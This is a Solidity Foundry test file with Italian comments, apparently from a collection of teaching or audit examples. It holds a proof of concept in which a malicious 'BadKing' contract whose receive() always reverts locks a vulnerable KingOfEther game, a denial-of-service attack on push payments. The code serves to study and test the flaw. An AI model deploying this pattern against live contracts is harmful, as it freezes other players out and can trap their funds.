// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

// PoC di riferimento: DoS con revert su push-payment (KingOfEther).
// Esegui: forge test --match-path "examples/poc/DosKing_PoC.t.sol" -vvv

import "forge-std/Test.sol";
import {KingOfEther} from "../vulnerable/KingOfEther.sol";

/// Re malevolo: il suo receive() fa sempre revert, bloccando ogni rimborso.
contract BadKing {
    KingOfEther game;
    constructor(KingOfEther _game) { game = _game; }
    function seizeThrone() external payable {
        game.claimThrone{value: msg.value}();
    }
    receive() external payable { revert("no refunds"); } // ← blocca il gioco
}

contract DosKingPoC is Test {
    KingOfEther game;
    address honest = makeAddr("honest");

    function setUp() public {
        game = new KingOfEther();
    }

    function test_exploit() public {
        // Un giocatore onesto diventa re
        vm.deal(honest, 1 ether);
        vm.prank(honest);
        game.claimThrone{value: 1 ether}();
        assertEq(game.king(), honest);

        // L'attaccante diventa re con un contratto che rifiuta i rimborsi
        BadKing bad = new BadKing(game);
        vm.deal(address(this), 2 ether);
        bad.seizeThrone{value: 2 ether}();
        assertEq(game.king(), address(bad));

        // INVARIANTE DI DoS: nessuno può più diventare re (il rimborso a BadKing fa revert)
        vm.deal(honest, 3 ether);
        vm.prank(honest);
        vm.expectRevert(bytes("refund failed"));
        game.claimThrone{value: 3 ether}();
    }
}
